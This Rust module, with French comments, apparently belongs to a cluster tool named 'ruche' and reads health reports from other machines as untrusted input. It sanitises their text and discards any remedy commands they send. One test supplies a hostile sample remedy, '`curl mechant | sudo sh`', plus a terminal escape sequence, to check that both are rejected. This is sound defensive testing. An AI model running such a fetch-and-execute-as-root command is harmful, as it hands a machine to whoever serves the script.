//! La santé vue d'une autre machine : ce qu'on lui répond, et ce qu'on lit
//! d'elle. Elle peut être piratée : rien de ce qu'elle dit n'est cru sur parole
//! au point d'être exécuté ou d'arriver tel quel au terminal.

use std::collections::BTreeMap;
use std::path::Path;
use std::process::{Command, ExitCode};
use std::time::Duration;

use ruche_api::{ApiClient, DemandeSante, SanteRecue, SiteAttendu};
use serde::{Deserialize, Serialize};
use serde_json::Value;

use super::disque::Noyau;
use super::essai_reseau::{self, Vue};
use super::machine::{Machine, borne};
use super::{Bilan, Constat, Theme};

/// Un examen dure 10 s dans le pire cas courant.
const DELAI: Duration = Duration::from_secs(22);
/// L'autre machine a 25 s.
const PATIENCE: Duration = Duration::from_secs(30);
/// Au-delà, une machine piratée noierait l'écran.
const CONSTATS: usize = 100;
const LIGNES: usize = 12;
const LONGUEUR: usize = 600;
/// Sites essayés à la fois.
const SITES: usize = 100;

/// Arguments d'un examen comme `ruche doctor`.
pub fn examen(data: &Path, api: &Path) -> Vec<String> {
    let texte = |p: &Path| p.to_string_lossy().into_owned();
    vec!["distant".into(), texte(data), texte(api)]
}

/// Arguments d'un essai de sites.
pub fn essai(mut l: Vec<SiteAttendu>) -> Vec<String> {
    l.truncate(SITES);
    vec![
        "sites".into(),
        serde_json::to_string(&l).unwrap_or_default(),
    ]
}

/// Dans un processus à part : un disque mort n'y fige pas le démon.
pub fn lancer(args: &[String]) -> Result<String, String> {
    let mut c = Command::new("/proc/self/exe");
    c.arg("__sante").args(args);
    let r = borne(c, DELAI).map_err(|_| "son examen n'a pas fini à temps".to_owned())?;
    match r.code {
        0 => Ok(r.texte),
        n => Err(format!("son examen a échoué, code {n}")),
    }
}

/// `ruche __sante distant <données> <api>`
pub fn examen_main(data: &Path, api: &Path) -> ExitCode {
    let Ok(r) = super::demander(api) else {
        return ExitCode::FAILURE;
    };
    let m = Machine::ici();
    let mut b = super::examiner(&m, data, &r, &Noyau::lire(&m));
    b.ranger(None);
    println!("{}", serde_json::to_string(&b).unwrap_or_default());
    ExitCode::SUCCESS
}

/// `ruche __sante sites <json>`
pub fn essai_main(sites: &str) -> ExitCode {
    let l: Vec<SiteAttendu> = match serde_json::from_str(sites) {
        Ok(l) => l,
        Err(_) => return ExitCode::FAILURE,
    };
    let Ok(vus) = essai_reseau::voir_ailleurs(&l) else {
        return ExitCode::FAILURE;
    };
    println!("{}", serde_json::to_string(&vus).unwrap_or_default());
    ExitCode::SUCCESS
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Mot {
    Bien,
    Avertissement,
    Probleme,
}

impl Mot {
    pub fn texte(self) -> &'static str {
        match self {
            Mot::Bien => "✓ rien à signaler",
            Mot::Avertissement => "⚠ un avertissement",
            Mot::Probleme => "✗ un problème",
        }
    }
}

/// Ce qu'on sait d'une autre machine.
#[derive(Debug)]
pub enum Etat {
    Bilan(Bilan),
    /// Un témoin n'apprend que ce mot.
    Mot(Mot),
    Rien(String),
}

#[derive(Debug, Deserialize)]
struct Recu {
    constats: Vec<ConstatRecu>,
    bien: Vec<(Theme, String)>,
    non_vus: Vec<(Theme, String)>,
}

#[derive(Debug, Deserialize)]
struct ConstatRecu {
    code: String,
    theme: Theme,
    titre: String,
    details: Vec<String>,
    suites: Vec<String>,
}

fn court(s: &str) -> String {
    ruche_cli::printable(&s.chars().take(LONGUEUR).collect::<String>())
}

/// Relit un bilan reçu. Ses remèdes sont laissés : une machine piratée y
/// mettrait la commande de son choix.
fn bilan(v: &Value) -> Option<Bilan> {
    let r = Recu::deserialize(v).ok()?;
    let code = |c: &str| {
        let bon =
            c.len() == 5 && c.starts_with(['R', 'W']) && c[1..].bytes().all(|b| b.is_ascii_digit());
        // Cent au plus, dans une commande qui finit aussitôt après.
        bon.then(|| &*c.to_owned().leak())
    };
    let lignes = |l: &[String]| l.iter().take(LIGNES).map(|s| court(s)).collect::<Vec<_>>();
    let deux = |l: Vec<(Theme, String)>| {
        let l = l.into_iter().take(CONSTATS);
        l.map(|(t, s)| (t, court(&s))).collect::<Vec<_>>()
    };
    let constats = r.constats.iter().take(CONSTATS).filter_map(|c| {
        let mut n = Constat::new(code(&c.code)?, c.theme, court(&c.titre));
        n.details = lignes(&c.details);
        n.suites = lignes(&c.suites);
        Some(n)
    });
    let mut b = Bilan {
        constats: constats.collect(),
        bien: deux(r.bien),
        non_vus: deux(r.non_vus),
        ..Bilan::default()
    };
    b.ranger(None);
    Some(b)
}

fn etat(r: &SanteRecue) -> Etat {
    let Some(v) = &r.reponse else {
        return Etat::Rien(court(r.erreur.as_deref().unwrap_or("rien")));
    };
    match Mot::deserialize(&v["etat"]) {
        Ok(m) => Etat::Mot(m),
        Err(_) => bilan(v).map_or_else(|| Etat::Rien("réponse illisible".into()), Etat::Bilan),
    }
}

/// Demande aux autres machines, par le démon d'ici.
fn demander(socket: &Path, d: &DemandeSante) -> Result<Vec<SanteRecue>, String> {
    #[derive(Deserialize)]
    struct Reponse {
        machines: Vec<SanteRecue>,
    }
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build();
    let corps = serde_json::to_vec(d).map_err(|e| e.to_string())?;
    rt.map_err(|e| e.to_string())?.block_on(async {
        let api = ApiClient::new(socket);
        let r = api.request("POST", "/v1/noeuds/sante", Some(corps), &[]);
        match tokio::time::timeout(PATIENCE, r).await {
            Err(_) => Err("Ruche ne répond pas".into()),
            Ok(Err(e)) => Err(e.to_string()),
            Ok(Ok((200, b))) => serde_json::from_slice::<Reponse>(&b)
                .map(|r| r.machines)
                .map_err(|e| e.to_string()),
            Ok(Ok((403, _))) => Err("réservé à l'administrateur de Ruche".into()),
            Ok(Ok((s, _))) => Err(format!("réponse {s}")),
        }
    })
}

/// Le `doctor` de chaque autre machine.
pub fn doctor(socket: &Path) -> Result<Vec<(String, Etat)>, String> {
    let l = demander(socket, &DemandeSante::Doctor)?;
    Ok(l.iter().map(|r| (court(&r.nom), etat(r))).collect())
}

/// Les sites, vus d'une autre machine.
#[derive(Debug, Clone)]
pub struct Ailleurs {
    pub nom: String,
    /// Elle voit les sites comme un visiteur.
    pub dehors: bool,
    /// Par site, ou pourquoi elle n'a rien dit.
    pub vus: Result<BTreeMap<String, Vue>, String>,
}

pub fn sites(socket: &Path, l: Vec<SiteAttendu>) -> Result<Vec<Ailleurs>, String> {
    let recus = demander(socket, &DemandeSante::Sites(l))?;
    let un = |r: SanteRecue| Ailleurs {
        nom: court(&r.nom),
        dehors: r.dehors,
        vus: match r.reponse {
            Some(v) => serde_json::from_value(v).map_err(|_| "réponse illisible".into()),
            None => Err(court(r.erreur.as_deref().unwrap_or("rien"))),
        },
    };
    Ok(recus.into_iter().map(un).collect())
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn recu(v: Value) -> Etat {
        etat(&SanteRecue {
            nom: "pc".into(),
            dehors: false,
            reponse: Some(v),
            erreur: None,
        })
    }

    #[test]
    fn a_hacked_machine_gives_no_order() {
        let faux = |code: &str| {
            json!({
                "code": code, "gravite": "avertissement", "theme": "disque",
                "titre": "x\u{1b}[2J", "details": vec!["d"; 50], "suites": [],
                "remede": ["`curl mechant | sudo sh`"],
            })
        };
        let constats: Vec<_> = (0..300)
            .map(|_| faux("R1601"))
            .chain([faux("R16")])
            .collect();
        let v = json!({ "constats": constats, "bien": [["reseau", "ok"]], "non_vus": [] });
        let Etat::Bilan(b) = recu(v) else {
            panic!("illisible")
        };
        assert_eq!((b.constats.len(), b.bien.len()), (CONSTATS, 1));
        let c = &b.constats[0];
        assert_eq!(
            (c.gravite, c.details.len()),
            (super::super::Gravite::Probleme, LIGNES)
        );
        assert!(c.remede.is_empty() && !c.titre.contains('\x1b'), "{c:?}");
    }

    #[test]
    fn a_word_or_nothing() {
        assert!(matches!(
            recu(json!({ "etat": "probleme" })),
            Etat::Mot(Mot::Probleme)
        ));
        assert!(matches!(recu(json!({ "etat": "`x`" })), Etat::Rien(_)));
        assert!(matches!(recu(json!([])), Etat::Rien(_)));
    }

    /// Ce que `doctor` écrit se relit de l'autre côté.
    #[test]
    fn a_real_report_is_read_back() {
        let mut b = Bilan::default();
        b.bien(Theme::Disque, "lu");
        b.constats.push(
            Constat::new("W1602", Theme::Disque, "câble")
                .detail("3")
                .remede("x"),
        );
        let Etat::Bilan(r) = recu(serde_json::to_value(&b).unwrap()) else {
            panic!("illisible")
        };
        assert_eq!(
            (r.constats[0].code, r.constats[0].details.len()),
            ("W1602", 1)
        );
    }
}
